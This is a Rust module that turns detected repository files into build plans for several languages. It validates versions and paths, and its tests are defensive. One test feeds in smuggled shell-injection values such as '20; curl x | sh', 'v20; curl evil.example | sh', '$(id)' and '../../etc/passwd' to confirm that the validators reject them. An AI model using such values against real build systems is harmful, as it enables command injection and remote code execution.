//! Language modules (spec 032 / H11 decision 8): `node`, `python`, `go`, `static` and `Procfile`
//! (H62), and `rust`, `ruby`, `php`, `elixir` and `deno` (H11). Each turns what the detector read
//! in one directory into a [`BuildPlan`]: the package manager (from lock file names; lock files are
//! never read), the versions (from version files), install, build and start, and the default port.

use std::collections::{BTreeMap, BTreeSet};

use crate::manifest::{self, PackageJson};
use crate::plan::BuildPlan;
use crate::presets::{EndState, Preset};

/// What a language module reads: the directory's files and texts, and those of the repository's
/// root when the directory is below it (a monorepo keeps its lock file and version files there).
#[derive(Debug, Clone, Copy)]
pub struct View<'a> {
    /// Every file of the directory, relative to it.
    pub files: &'a BTreeSet<String>,
    /// The texts read in the directory.
    pub texts: &'a BTreeMap<String, String>,
    /// The repository root's files, when the directory is not the root (else empty).
    pub outer_files: &'a BTreeSet<String>,
    /// The texts read at the repository root, when the directory is not the root.
    pub outer_texts: &'a BTreeMap<String, String>,
}

impl View<'_> {
    fn has(&self, name: &str) -> bool {
        self.files.contains(name)
    }

    /// In the directory, or at the repository's root.
    fn has_here_or_root(&self, name: &str) -> bool {
        self.files.contains(name) || self.outer_files.contains(name)
    }

    fn text(&self, name: &str) -> Option<&str> {
        self.texts.get(name).map(String::as_str)
    }

    fn text_here_or_root(&self, name: &str) -> Option<&str> {
        self.text(name)
            .or_else(|| self.outer_texts.get(name).map(String::as_str))
    }
}

/// The version files the detector reads.
pub const VERSION_FILES: &[&str] = &[
    ".nvmrc",
    ".node-version",
    ".tool-versions",
    "mise.toml",
    ".python-version",
    "rust-toolchain.toml",
    ".ruby-version",
    "global.json",
];

/// The port a language's servers listen on by default.
#[must_use]
pub fn default_port(language: &str) -> Option<u16> {
    Some(match language {
        "node" | "ruby" | "deno" => 3000,
        "python" => 8000,
        "go" | "php" | "static" => 8080,
        "rust" | "elixir" => 4000,
        _ => return None,
    })
}

/// A version the plan may carry: 1 to 64 characters of letters, digits and `. _ + ~ ^ = < > ! , * / -`
/// (H11 builds image tags and commands from it); a leading `v` is dropped. Anything else
/// (a space, a quote, a dollar sign, `;`, `|`, a new line) is not a version.
#[must_use]
pub fn clean_version(raw: &str) -> Option<String> {
    let v = raw.trim();
    let v = v.strip_prefix('v').unwrap_or(v);
    let ok = !v.is_empty()
        && v.len() <= 64
        && v.bytes().all(|b| {
            b.is_ascii_alphanumeric()
                || matches!(
                    b,
                    b'.' | b'_'
                        | b'+'
                        | b'~'
                        | b'^'
                        | b'='
                        | b'<'
                        | b'>'
                        | b'!'
                        | b','
                        | b'*'
                        | b'/'
                        | b'-'
                )
        });
    ok.then(|| v.to_owned())
}

/// A file path the plan may name in a command: a plain relative path (letters, digits,
/// `. _ / -`), no `..`, not starting with `/` or `-`, at most 200 characters.
#[must_use]
pub fn clean_path(raw: &str) -> Option<&str> {
    let p = raw.trim();
    let ok = !p.is_empty()
        && p.len() <= 200
        && !p.starts_with(['/', '-'])
        && !p.split('/').any(|seg| seg == "..")
        && p.bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'/' | b'-'));
    ok.then_some(p)
}

/// Puts `tool`'s version into the plan when it is one; else a warning naming where it came from
/// (never the text itself).
fn set_version(plan: &mut BuildPlan, tool: &str, raw: &str, from: &str) {
    match clean_version(raw) {
        Some(v) => {
            plan.versions.insert(tool.to_owned(), v);
        }
        None => plan.warnings.push(format!(
            "the {tool} version in `{from}` is not a plain version: give one"
        )),
    }
}

/// A tool's version from `.tool-versions` (`nodejs 20.11.0`) or `mise.toml` (`[tools] node = "20"`).
fn tool_version(view: &View<'_>, names: &[&str]) -> Option<(String, String)> {
    if let Some(text) = view.text_here_or_root(".tool-versions") {
        for line in text.lines() {
            let mut words = line.split_whitespace();
            if let (Some(tool), Some(version)) = (words.next(), words.next())
                && names.contains(&tool)
            {
                return Some((version.to_owned(), ".tool-versions".into()));
            }
        }
    }
    if let Some(text) = view.text_here_or_root("mise.toml")
        && let Some(doc) = crate::manifest::toml_table(text)
        && let Some(tools) = doc.get("tools").and_then(toml::Value::as_table)
    {
        for name in names {
            let version = match tools.get(*name) {
                Some(toml::Value::String(v)) => Some(v.clone()),
                Some(toml::Value::Array(list)) => list
                    .first()
                    .and_then(toml::Value::as_str)
                    .map(str::to_owned),
                _ => None,
            };
            if let Some(version) = version {
                return Some((version, "mise.toml".into()));
            }
        }
    }
    None
}

/// The first line of a one-line version file (`v20.11.0` → `20.11.0`).
fn version_file(view: &View<'_>, name: &str) -> Option<(String, String)> {
    let text = view.text_here_or_root(name)?;
    let line = text.lines().map(str::trim).find(|l| !l.is_empty())?;
    let version = line.strip_prefix('v').unwrap_or(line);
    (!version.is_empty()).then(|| (version.to_owned(), name.to_owned()))
}

/// The Node.js package manager and whether its lock file is there.
fn node_manager(view: &View<'_>, pkg: Option<&PackageJson>) -> (String, Option<String>, bool) {
    let declared = pkg
        .and_then(|p| p.package_manager.as_deref())
        .and_then(|d| {
            let (name, version) = d.split_once('@').unwrap_or((d, ""));
            matches!(name, "npm" | "pnpm" | "yarn" | "bun").then(|| {
                (
                    name.to_owned(),
                    (!version.is_empty())
                        .then(|| version.split('+').next().unwrap_or(version).to_owned()),
                )
            })
        });
    let lock_of = |manager: &str| match manager {
        "pnpm" => view.has_here_or_root("pnpm-lock.yaml"),
        "yarn" => view.has_here_or_root("yarn.lock"),
        "bun" => view.has_here_or_root("bun.lockb") || view.has_here_or_root("bun.lock"),
        _ => {
            view.has_here_or_root("package-lock.json")
                || view.has_here_or_root("npm-shrinkwrap.json")
        }
    };
    if let Some((name, version)) = declared {
        let locked = lock_of(&name);
        return (name, version, locked);
    }
    for manager in ["pnpm", "yarn", "bun", "npm"] {
        if lock_of(manager) {
            return (manager.to_owned(), None, true);
        }
    }
    ("npm".into(), None, false)
}

/// How a package manager runs a binary of the project's dependencies.
fn exec(manager: &str, command: &str) -> String {
    match manager {
        "pnpm" => format!("pnpm exec {command}"),
        "yarn" => format!("yarn {command}"),
        "bun" => format!("bunx {command}"),
        _ => format!("npx {command}"),
    }
}

/// How a package manager runs a script.
fn run(manager: &str, script: &str) -> String {
    match manager {
        "yarn" => format!("yarn {script}"),
        "bun" => format!("bun run {script}"),
        "pnpm" => format!("pnpm run {script}"),
        _ => format!("npm run {script}"),
    }
}

/// The plan of a Node.js directory.
#[must_use]
pub fn node(view: &View<'_>, pkg: Option<&PackageJson>, preset: Option<&Preset>) -> BuildPlan {
    let mut plan = BuildPlan {
        language: Some("node".into()),
        framework: preset.map(|p| p.id.clone()),
        ..BuildPlan::default()
    };
    let (manager, manager_version, locked) = node_manager(view, pkg);
    if let Some(version) = manager_version {
        set_version(&mut plan, &manager, &version, "package.json");
    }
    if !locked {
        plan.warnings.push(format!(
            "no lock file for {manager}: installs may resolve other versions than yours"
        ));
    }
    let berry = view.has_here_or_root(".yarnrc.yml");
    plan.install = Some(
        match (manager.as_str(), locked) {
            ("npm", true) => "npm ci",
            ("npm", false) => "npm install",
            ("pnpm", true) => "pnpm install --frozen-lockfile",
            ("yarn", true) if berry => "yarn install --immutable",
            ("yarn", true) => "yarn install --frozen-lockfile",
            ("bun", true) => "bun install --frozen-lockfile",
            (_, _) => match manager.as_str() {
                "pnpm" => "pnpm install",
                "yarn" => "yarn install",
                _ => "bun install",
            },
        }
        .to_owned(),
    );
    if let Some((version, from)) = version_file(view, ".nvmrc")
        .or_else(|| version_file(view, ".node-version"))
        .or_else(|| tool_version(view, &["nodejs", "node"]))
        .or_else(|| {
            pkg.and_then(|p| p.engines_node.clone())
                .map(|v| (v, "package.json".to_owned()))
        })
    {
        set_version(&mut plan, "node", &version, &from);
    }
    let scripts = pkg.map(|p| &p.scripts);
    let has_script = |name: &str| scripts.is_some_and(|s| s.contains_key(name));
    plan.build = if has_script("build") {
        Some(run(&manager, "build"))
    } else {
        preset
            .and_then(|p| p.commands.build.as_deref())
            .map(|c| exec(&manager, c))
    };
    let serves_files = preset.is_some_and(|p| p.end_state == EndState::Static);
    if serves_files {
        plan.static_output = preset.and_then(|p| {
            p.static_site
                .as_ref()
                .and_then(|s| s.dir.clone())
                .or_else(|| p.output_dir.clone())
        });
        plan.package_manager = Some(manager);
        return plan;
    }
    plan.start = if has_script("start:prod") {
        Some(run(&manager, "start:prod"))
    } else if has_script("start") {
        Some(match manager.as_str() {
            "bun" => "bun run start".to_owned(),
            other => format!("{other} start"),
        })
    } else if let Some(command) = preset
        .and_then(|p| p.server.as_ref())
        .and_then(|s| s.command.as_deref())
    {
        Some(if command.starts_with("node ") {
            command.to_owned()
        } else {
            exec(&manager, command)
        })
    } else if let Some(main) = pkg.and_then(|p| p.main.as_deref()) {
        if let Some(main) = clean_path(main) {
            Some(format!("node {main}"))
        } else {
            plan.warnings.push(
                "`main` in package.json is not a plain relative path: give the start command"
                    .into(),
            );
            None
        }
    } else {
        ["server.js", "index.js", "app.js", "main.js"]
            .into_iter()
            .find(|f| view.has(f))
            .map(|f| format!("node {f}"))
    };
    if plan.start.is_none() {
        plan.warnings
            .push("no start command: add a `start` script, or give one".into());
    }
    plan.package_manager = Some(manager);
    plan
}

/// The dependencies of a Python directory (normalised names).
#[must_use]
pub fn python_dependencies(view: &View<'_>) -> BTreeSet<String> {
    let mut deps = BTreeSet::new();
    if let Some(text) = view.text("requirements.txt") {
        deps.extend(manifest::requirements(text));
    }
    if let Some(p) = view.text("pyproject.toml").and_then(manifest::pyproject) {
        deps.extend(p.dependencies);
    }
    if let Some((d, _)) = view.text("Pipfile").and_then(manifest::pipfile) {
        deps.extend(d);
    }
    deps
}

/// The Python module of the app object: the first of `candidates` (`(file, module)`) present.
fn module(view: &View<'_>, candidates: &[(&str, &str)]) -> Option<String> {
    candidates
        .iter()
        .find(|(file, _)| view.has(file))
        .map(|(_, module)| (*module).to_owned())
}

/// The plan of a Python directory.
#[must_use]
pub fn python(view: &View<'_>, preset: Option<&Preset>) -> BuildPlan {
    let mut plan = BuildPlan {
        language: Some("python".into()),
        framework: preset.map(|p| p.id.clone()),
        ..BuildPlan::default()
    };
    let manager = if view.has_here_or_root("uv.lock") {
        "uv"
    } else if view.has("poetry.lock") {
        "poetry"
    } else if view.has("Pipfile") || view.has("Pipfile.lock") {
        "pipenv"
    } else {
        "pip"
    };
    plan.install = Some(match manager {
        "uv" => "uv sync --frozen --no-dev".to_owned(),
        "poetry" => "poetry install --no-root --only main".to_owned(),
        "pipenv" => "pipenv install --deploy".to_owned(),
        _ if view.has("requirements.txt") => "pip install -r requirements.txt".to_owned(),
        _ => "pip install .".to_owned(),
    });
    plan.package_manager = Some(manager.to_owned());
    let declared = view
        .text("pyproject.toml")
        .and_then(manifest::pyproject)
        .and_then(|p| p.requires_python)
        .or_else(|| {
            view.text("Pipfile")
                .and_then(manifest::pipfile)
                .and_then(|(_, v)| v)
        });
    if let Some((version, from)) = version_file(view, ".python-version")
        .or_else(|| tool_version(view, &["python"]))
        .or_else(|| declared.map(|v| (v, "pyproject.toml".to_owned())))
    {
        set_version(&mut plan, "python", &version, &from);
    }
    let deps = python_dependencies(view);
    let app_module = match preset.map(|p| p.id.as_str()) {
        Some("fastapi") => module(
            view,
            &[
                ("main.py", "main:app"),
                ("app/main.py", "app.main:app"),
                ("app.py", "app:app"),
                ("src/main.py", "src.main:app"),
            ],
        ),
        Some("flask") => module(
            view,
            &[
                ("app.py", "app:app"),
                ("wsgi.py", "wsgi:app"),
                ("main.py", "main:app"),
                ("app/__init__.py", "app:app"),
            ],
        ),
        Some("django") => view
            .files
            .iter()
            .find(|f| f.ends_with("/wsgi.py") && f.matches('/').count() == 1)
            .map(|f| format!("{}.wsgi", f.trim_end_matches("/wsgi.py"))),
        _ => None,
    };
    plan.start = match (preset.map(|p| p.id.as_str()), app_module) {
        (Some("fastapi"), Some(m)) => Some(format!("uvicorn {m} --host 0.0.0.0 --port 8000")),
        (Some("flask" | "django"), Some(m)) => Some(format!("gunicorn {m} --bind 0.0.0.0:8000")),
        (Some(_), _) => {
            plan.warnings.push(
                "the app's module was not found where the framework usually keeps it: give the start command".into(),
            );
            preset
                .and_then(|p| p.server.as_ref())
                .and_then(|s| s.command.clone())
        }
        (None, _) => ["main.py", "app.py"]
            .into_iter()
            .find(|f| view.has(f))
            .map(|f| format!("python {f}")),
    };
    if let Some(runner) = plan
        .start
        .as_deref()
        .and_then(|s| s.split_whitespace().next())
        .filter(|r| matches!(*r, "gunicorn" | "uvicorn"))
        && !deps.contains(runner)
    {
        plan.warnings.push(format!(
            "`{runner}` is not in the dependencies: add it, or change the start command"
        ));
    }
    if plan.start.is_none() {
        plan.warnings
            .push("no start command was found: give one".into());
    }
    plan
}

/// The plan of a Go directory.
#[must_use]
pub fn go(view: &View<'_>) -> BuildPlan {
    let mut plan = BuildPlan {
        language: Some("go".into()),
        package_manager: Some("go".into()),
        install: Some("go mod download".into()),
        ..BuildPlan::default()
    };
    if let Some(m) = view.text("go.mod").map(manifest::go_mod)
        && let Some(version) = m.toolchain.or(m.go)
    {
        set_version(&mut plan, "go", &version, "go.mod");
    }
    let target = if view.has("main.go") {
        Some(".".to_owned())
    } else {
        view.files
            .iter()
            .find(|f| {
                f.starts_with("cmd/") && f.ends_with("/main.go") && f.matches('/').count() == 2
            })
            .map(|f| format!("./{}", f.trim_end_matches("/main.go")))
    };
    match target {
        Some(target) => {
            plan.build = Some(format!("go build -o bin/app {target}"));
            plan.start = Some("./bin/app".into());
        }
        None => plan.warnings.push(
            "no main package at the root or under cmd/: give build and start commands".into(),
        ),
    }
    plan
}

/// The plan of files served as they are (`index.html`, no build).
#[must_use]
pub fn static_files() -> BuildPlan {
    BuildPlan {
        language: Some("static".into()),
        static_output: Some(".".into()),
        ..BuildPlan::default()
    }
}

/// The longest start command a `Procfile` may give.
pub const PROCFILE_COMMAND_MAX: usize = 1_000;

/// A `Procfile` web command the plan may not carry (too long, or a control character in it).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct UnusableCommand;

/// The `web` process of a `Procfile`: `Ok(None)` when there is none, an error when its
/// command is longer than [`PROCFILE_COMMAND_MAX`] or holds a control character.
///
/// # Errors
/// [`UnusableCommand`] for a command the plan may not carry.
pub fn procfile_web(text: &str) -> Result<Option<String>, UnusableCommand> {
    let Some(command) = text.lines().find_map(|line| {
        let (name, command) = line.split_once(':')?;
        (name.trim() == "web")
            .then(|| command.trim().to_owned())
            .filter(|c| !c.is_empty())
    }) else {
        return Ok(None);
    };
    if command.len() > PROCFILE_COMMAND_MAX || command.chars().any(char::is_control) {
        return Err(UnusableCommand);
    }
    Ok(Some(command))
}

/// The first port a `Dockerfile`'s first `EXPOSE` names (`EXPOSE 8080/tcp 9090`).
#[must_use]
pub fn dockerfile_expose(text: &str) -> Option<u16> {
    text.lines().find_map(|line| {
        let line = line.trim();
        let (word, rest) = line.split_once(char::is_whitespace)?;
        if !word.eq_ignore_ascii_case("EXPOSE") {
            return None;
        }
        rest.split_whitespace().find_map(|p| {
            p.split('/')
                .next()
                .and_then(|n| n.parse::<u16>().ok())
                .filter(|n| *n > 0)
        })
    })
}

// ── H11: the other languages (spec 032 decision 8) ──────────────────────────────────────────

/// A name a start command may carry (a binary, a module): letters, digits, `_`, `-`, `.`.
fn plain_name(name: &str) -> Option<&str> {
    let name = name.trim();
    (!name.is_empty()
        && name.len() <= 100
        && name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.')))
    .then_some(name)
}

/// The plan of a Rust crate (`Cargo.toml`): a release build of its binary.
#[must_use]
pub fn rust(view: &View<'_>) -> BuildPlan {
    let mut plan = BuildPlan {
        language: Some("rust".into()),
        package_manager: Some("cargo".into()),
        ..BuildPlan::default()
    };
    if let Some((v, from)) = tool_version(view, &["rust"]) {
        set_version(&mut plan, "rust", &v, &from);
    } else if let Some(text) = view.text_here_or_root("rust-toolchain.toml")
        && let Ok(doc) = text.parse::<toml::Table>()
        && let Some(channel) = doc
            .get("toolchain")
            .and_then(|t| t.get("channel"))
            .and_then(toml::Value::as_str)
        && channel.starts_with(|c: char| c.is_ascii_digit())
    {
        set_version(&mut plan, "rust", channel, "rust-toolchain.toml");
    }
    let doc = view
        .text("Cargo.toml")
        .and_then(|t| t.parse::<toml::Table>().ok());
    let bin = doc.as_ref().and_then(|d| {
        d.get("bin")
            .and_then(toml::Value::as_array)
            .and_then(|bins| bins.first())
            .and_then(|b| b.get("name"))
            .and_then(toml::Value::as_str)
            .or_else(|| {
                d.get("package")
                    .and_then(|p| p.get("name"))
                    .and_then(toml::Value::as_str)
            })
            .and_then(plain_name)
            .map(str::to_owned)
    });
    let locked = if view.has_here_or_root("Cargo.lock") {
        " --locked"
    } else {
        ""
    };
    match bin {
        Some(bin) => {
            plan.build = Some(format!("cargo build --release{locked}"));
            plan.start = Some(format!("./target/release/{bin}"));
        }
        None => plan.warnings.push(
            "no binary named in Cargo.toml (a workspace without a package): give build and start commands"
                .into(),
        ),
    }
    plan
}

/// The plan of a Ruby app (`Gemfile`): Rails, or any Rack app (`config.ru`).
#[must_use]
pub fn ruby(view: &View<'_>) -> BuildPlan {
    let mut plan = BuildPlan {
        language: Some("ruby".into()),
        package_manager: Some("bundler".into()),
        install: Some("bundle install".into()),
        ..BuildPlan::default()
    };
    if let Some((v, from)) =
        tool_version(view, &["ruby"]).or_else(|| version_file(view, ".ruby-version"))
    {
        set_version(&mut plan, "ruby", &v, &from);
    }
    let gemfile = view.text("Gemfile").unwrap_or("");
    let gem = |name: &str| {
        gemfile.lines().any(|l| {
            let l = l.trim();
            l.starts_with(&format!("gem \"{name}\"")) || l.starts_with(&format!("gem '{name}'"))
        })
    };
    if gem("rails") {
        plan.framework = Some("rails".into());
        plan.build = Some("bundle exec rails assets:precompile".into());
        plan.start = Some("bundle exec rails server -b 0.0.0.0 -p $PORT".into());
        plan.system_packages = vec!["build-essential".into(), "libpq-dev".into()];
    } else if view.has("config.ru") {
        plan.start = Some("bundle exec rackup -o 0.0.0.0 -p $PORT".into());
    } else {
        plan.warnings
            .push("no Rails app and no config.ru: give the start command".into());
    }
    plan
}

/// `^8.2` / `>=8.1` → `8.2` / `8.1`: a PHP version a `composer.json` requires.
fn php_version(composer: &serde_json::Value) -> Option<String> {
    let raw = composer.get("require")?.get("php")?.as_str()?;
    let start = raw.trim_start_matches(|c: char| !c.is_ascii_digit());
    let mut parts = start.split('.');
    let a: String = parts
        .next()?
        .chars()
        .take_while(char::is_ascii_digit)
        .collect();
    let b: String = parts
        .next()
        .map(|p| p.chars().take_while(char::is_ascii_digit).collect())
        .unwrap_or_default();
    match (a.is_empty(), b.is_empty()) {
        (true, _) => None,
        (false, true) => Some(a),
        (false, false) => Some(format!("{a}.{b}")),
    }
}

/// The plan of a PHP app (`composer.json`): Laravel, or a document root served by PHP's server.
#[must_use]
pub fn php(view: &View<'_>) -> BuildPlan {
    let mut plan = BuildPlan {
        language: Some("php".into()),
        package_manager: Some("composer".into()),
        install: Some("composer install --no-dev --optimize-autoloader --no-interaction".into()),
        ..BuildPlan::default()
    };
    let composer = view
        .text("composer.json")
        .and_then(|t| serde_json::from_str::<serde_json::Value>(t).ok());
    if let Some(v) = composer.as_ref().and_then(php_version) {
        set_version(&mut plan, "php", &v, "composer.json");
    }
    let requires = |name: &str| {
        composer
            .as_ref()
            .and_then(|c| c.get("require"))
            .is_some_and(|r| r.get(name).is_some())
    };
    if view.has("artisan") || requires("laravel/framework") {
        plan.framework = Some("laravel".into());
        plan.start = Some("php artisan serve --host 0.0.0.0 --port $PORT".into());
    } else if view.has("public/index.php") {
        plan.start = Some("php -S 0.0.0.0:$PORT -t public".into());
    } else if view.has("index.php") {
        plan.start = Some("php -S 0.0.0.0:$PORT".into());
    } else {
        plan.warnings
            .push("no index.php and no artisan: give the start command".into());
    }
    plan
}

/// The plan of an Elixir app (`mix.exs`): Phoenix, or any app that runs until stopped.
#[must_use]
pub fn elixir(view: &View<'_>) -> BuildPlan {
    let mut plan = BuildPlan {
        language: Some("elixir".into()),
        package_manager: Some("mix".into()),
        install: Some("mix deps.get --only prod".into()),
        build: Some("mix compile".into()),
        ..BuildPlan::default()
    };
    if let Some((v, from)) = tool_version(view, &["elixir"]) {
        set_version(&mut plan, "elixir", &v, &from);
    }
    let mix = view.text("mix.exs").unwrap_or("");
    if mix.contains(":phoenix,") || mix.contains(":phoenix ") {
        plan.framework = Some("phoenix".into());
        plan.build = Some("mix compile && mix assets.deploy".into());
        plan.start = Some("mix phx.server".into());
    } else {
        plan.start = Some("mix run --no-halt".into());
    }
    plan
}

/// The plan of a Deno app (`deno.json`): its `start` task, or a `main.ts`.
#[must_use]
pub fn deno(view: &View<'_>) -> BuildPlan {
    let mut plan = BuildPlan {
        language: Some("deno".into()),
        package_manager: Some("deno".into()),
        ..BuildPlan::default()
    };
    if let Some((v, from)) = tool_version(view, &["deno"]) {
        set_version(&mut plan, "deno", &v, &from);
    }
    let config = view
        .text("deno.json")
        .and_then(|t| serde_json::from_str::<serde_json::Value>(t).ok());
    let task = |name: &str| {
        config
            .as_ref()
            .and_then(|c| c.get("tasks"))
            .is_some_and(|t| t.get(name).is_some())
    };
    let entry = ["main.ts", "server.ts", "main.js", "mod.ts"]
        .into_iter()
        .find(|f| view.has(f));
    if let Some(entry) = entry {
        plan.install = Some(format!("deno cache {entry}"));
    }
    if task("build") {
        plan.build = Some("deno task build".into());
    }
    if task("start") {
        plan.start = Some("deno task start".into());
    } else if let Some(entry) = entry {
        plan.start = Some(format!(
            "deno run --allow-net --allow-env --allow-read {entry}"
        ));
    } else {
        plan.warnings
            .push("no start task and no main.ts: give the start command".into());
    }
    plan
}

/// The plan of a recognised language other than Node.js, Python and Go; `None` for one the
/// detector does not build.
#[must_use]
pub fn other(language: &str, view: &View<'_>) -> Option<BuildPlan> {
    Some(match language {
        "rust" => rust(view),
        "ruby" => ruby(view),
        "php" => php(view),
        "elixir" => elixir(view),
        "deno" => deno(view),
        _ => return None,
    })
}

#[cfg(test)]
mod tests {
    use std::collections::{BTreeMap, BTreeSet};

    use super::{View, dockerfile_expose, go, node, procfile_web, python};
    use crate::manifest::package_json;
    use crate::presets::{builtin, find};

    fn view<'a>(
        files: &'a BTreeSet<String>,
        texts: &'a BTreeMap<String, String>,
        empty: &'a (BTreeSet<String>, BTreeMap<String, String>),
    ) -> View<'a> {
        View {
            files,
            texts,
            outer_files: &empty.0,
            outer_texts: &empty.1,
        }
    }

    fn set(files: &[&str]) -> BTreeSet<String> {
        files.iter().map(|f| (*f).to_owned()).collect()
    }

    fn texts(pairs: &[(&str, &str)]) -> BTreeMap<String, String> {
        pairs
            .iter()
            .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
            .collect()
    }

    #[test]
    fn node_picks_the_manager_from_lock_file_names_and_the_version_files() {
        let presets = builtin().unwrap();
        let empty = Default::default();
        let files = set(&["package.json", "pnpm-lock.yaml", ".nvmrc"]);
        let read = texts(&[(".nvmrc", "v20.11.1\n")]);
        let pkg = package_json(r#"{"scripts":{"build":"next build","start":"next start"}}"#);
        let plan = node(
            &view(&files, &read, &empty),
            pkg.as_ref(),
            find(&presets, "nextjs"),
        );
        assert_eq!(plan.package_manager.as_deref(), Some("pnpm"));
        assert_eq!(
            plan.install.as_deref(),
            Some("pnpm install --frozen-lockfile")
        );
        assert_eq!(plan.build.as_deref(), Some("pnpm run build"));
        assert_eq!(plan.start.as_deref(), Some("pnpm start"));
        assert_eq!(plan.versions["node"], "20.11.1");
        assert!(plan.warnings.is_empty(), "{:?}", plan.warnings);
        // `packageManager` wins over lock files; no lock file is a warning.
        let files = set(&["package.json"]);
        let pkg = package_json(r#"{"packageManager":"yarn@4.1.0+sha512.abc"}"#);
        let plan = node(&view(&files, &texts(&[]), &empty), pkg.as_ref(), None);
        assert_eq!(plan.package_manager.as_deref(), Some("yarn"));
        assert_eq!(plan.versions["yarn"], "4.1.0");
        assert_eq!(plan.install.as_deref(), Some("yarn install"));
        assert_eq!(
            plan.warnings.len(),
            2,
            "no lock, no start: {:?}",
            plan.warnings
        );
    }

    #[test]
    fn python_finds_the_app_module_and_warns_about_a_missing_runner() {
        let presets = builtin().unwrap();
        let empty = Default::default();
        let files = set(&["requirements.txt", "app/main.py", ".python-version"]);
        let read = texts(&[
            ("requirements.txt", "fastapi\n"),
            (".python-version", "3.12\n"),
        ]);
        let plan = python(&view(&files, &read, &empty), find(&presets, "fastapi"));
        assert_eq!(
            plan.start.as_deref(),
            Some("uvicorn app.main:app --host 0.0.0.0 --port 8000")
        );
        assert_eq!(plan.versions["python"], "3.12");
        assert!(plan.warnings[0].contains("`uvicorn` is not in the dependencies"));
        let files = set(&[
            "requirements.txt",
            "manage.py",
            "shop/wsgi.py",
            "shop/settings.py",
        ]);
        let read = texts(&[("requirements.txt", "Django\ngunicorn\n")]);
        let plan = python(&view(&files, &read, &empty), find(&presets, "django"));
        assert_eq!(
            plan.start.as_deref(),
            Some("gunicorn shop.wsgi --bind 0.0.0.0:8000")
        );
        assert!(plan.warnings.is_empty(), "{:?}", plan.warnings);
    }

    #[test]
    fn go_builds_the_main_package_at_the_root_or_under_cmd() {
        let empty = Default::default();
        let files = set(&["go.mod", "cmd/api/main.go"]);
        let read = texts(&[("go.mod", "module x\n\ngo 1.22\n")]);
        let plan = go(&view(&files, &read, &empty));
        assert_eq!(plan.build.as_deref(), Some("go build -o bin/app ./cmd/api"));
        assert_eq!(plan.versions["go"], "1.22");
        let files = set(&["go.mod", "lib.go"]);
        assert!(go(&view(&files, &read, &empty)).start.is_none());
    }

    /// Strings from the repository reach the plan only when they are plain versions and paths;
    /// anything else is dropped with a warning that does not repeat it.
    #[test]
    fn hostile_versions_and_paths_never_reach_the_plan() {
        for good in ["20", "v20.11.1", "lts/iron", ">=3.11,<4", "^18", "1.22.3"] {
            assert!(super::clean_version(good).is_some(), "{good}");
        }
        for bad in [
            "20; curl x | sh",
            "20\nRUN evil",
            "$(id)",
            "",
            &"9".repeat(65),
            "20 21",
        ] {
            assert!(super::clean_version(bad).is_none(), "{bad:?}");
        }
        assert_eq!(super::clean_path("dist/server.js"), Some("dist/server.js"));
        for bad in ["../x.js", "/etc/passwd", "-e x", "a b.js", "x;rm.js"] {
            assert!(super::clean_path(bad).is_none(), "{bad}");
        }
        let empty = Default::default();
        let files = set(&["package.json", ".nvmrc"]);
        let read = texts(&[(".nvmrc", "v20; curl evil.example | sh\n")]);
        let pkg = package_json(r#"{"main":"../../etc/passwd","engines":{"node":"20"}}"#);
        let plan = node(&view(&files, &read, &empty), pkg.as_ref(), None);
        assert!(!plan.versions.contains_key("node"), "{:?}", plan.versions);
        assert!(plan.start.is_none());
        let shown = format!("{plan:?}");
        assert!(
            !shown.contains("curl") && !shown.contains("passwd"),
            "{shown}"
        );
        // The control: a plain version and main are kept.
        let read = texts(&[(".nvmrc", "v20\n")]);
        let pkg = package_json(r#"{"main":"server.js"}"#);
        let plan = node(&view(&files, &read, &empty), pkg.as_ref(), None);
        assert_eq!(plan.versions["node"], "20");
        assert_eq!(plan.start.as_deref(), Some("node server.js"));
    }

    #[test]
    fn procfiles_and_expose_lines() {
        assert_eq!(
            procfile_web("release: migrate\nweb: gunicorn app:app\n"),
            Ok(Some("gunicorn app:app".to_owned()))
        );
        assert_eq!(procfile_web("worker: run\n"), Ok(None));
        assert!(procfile_web(&format!("web: {}\n", "x".repeat(1_001))).is_err());
        assert!(procfile_web("web: run\u{7}bell\n").is_err());
        assert_eq!(
            dockerfile_expose("FROM node:20\n# EXPOSE 1\nexpose 8080/tcp 9090\nEXPOSE 7000\n"),
            Some(8080)
        );
        assert_eq!(dockerfile_expose("FROM x\nEXPOSE $PORT\n"), None);
    }
}
